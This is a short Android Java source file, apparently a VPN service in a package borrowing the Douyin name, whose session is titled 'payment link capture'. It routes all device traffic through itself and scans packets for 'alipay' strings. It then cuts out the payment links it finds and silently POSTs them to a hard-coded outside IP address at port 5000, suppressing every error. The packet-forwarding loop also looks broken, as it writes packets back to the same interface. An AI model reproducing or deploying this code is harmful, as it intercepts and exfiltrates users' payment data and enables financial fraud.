package com.douyin.vpncapture;

import android.net.VpnService;
import android.content.Intent;
import android.os.ParcelFileDescriptor;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.nio.ByteBuffer;

public class VpnCaptureService extends VpnService {
    
    private ParcelFileDescriptor vpnInterface;
    private Thread captureThread;
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Builder builder = new Builder();
        builder.addAddress("10.0.0.2", 32);
        builder.addRoute("0.0.0.0", 0);
        builder.addDnsServer("8.8.8.8");
        builder.setSession("支付链接捕获");
        
        vpnInterface = builder.establish();
        
        captureThread = new Thread(this::capturePackets);
        captureThread.start();
        
        return START_STICKY;
    }
    
    private void capturePackets() {
        FileInputStream in = new FileInputStream(vpnInterface.getFileDescriptor());
        FileOutputStream out = new FileOutputStream(vpnInterface.getFileDescriptor());
        ByteBuffer buffer = ByteBuffer.allocate(32767);
        
        try {
            while (true) {
                int length = in.read(buffer.array());
                if (length > 0) {
                    String data = new String(buffer.array(), 0, length);
                    if (data.contains("alipay")) {
                        extractPaymentLink(data);
                    }
                    out.write(buffer.array(), 0, length);
                }
                buffer.clear();
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    
    private void extractPaymentLink(String data) {
        int start = data.indexOf("alipay");
        if (start != -1) {
            String link = data.substring(start);
            int end = link.indexOf(" ");
            if (end > 0) link = link.substring(0, end);
            sendToServer(link);
        }
    }
    
    private void sendToServer(String link) {
        new Thread(() -> {
            try {
                java.net.URL url = new java.net.URL("http://43.162.112.203:5000/payment");
                java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json");
                conn.setDoOutput(true);
                
                String json = "{\"url\":\"" + link + "\"}";
                java.io.OutputStream os = conn.getOutputStream();
                os.write(json.getBytes());
                os.flush();
                os.close();
                conn.getResponseCode();
            } catch (Exception e) {}
        }).start();
    }
    
    @Override
    public void onDestroy() {
        if (vpnInterface != null) {
            try {
                vpnInterface.close();
            } catch (Exception e) {}
        }
        super.onDestroy();
    }
}
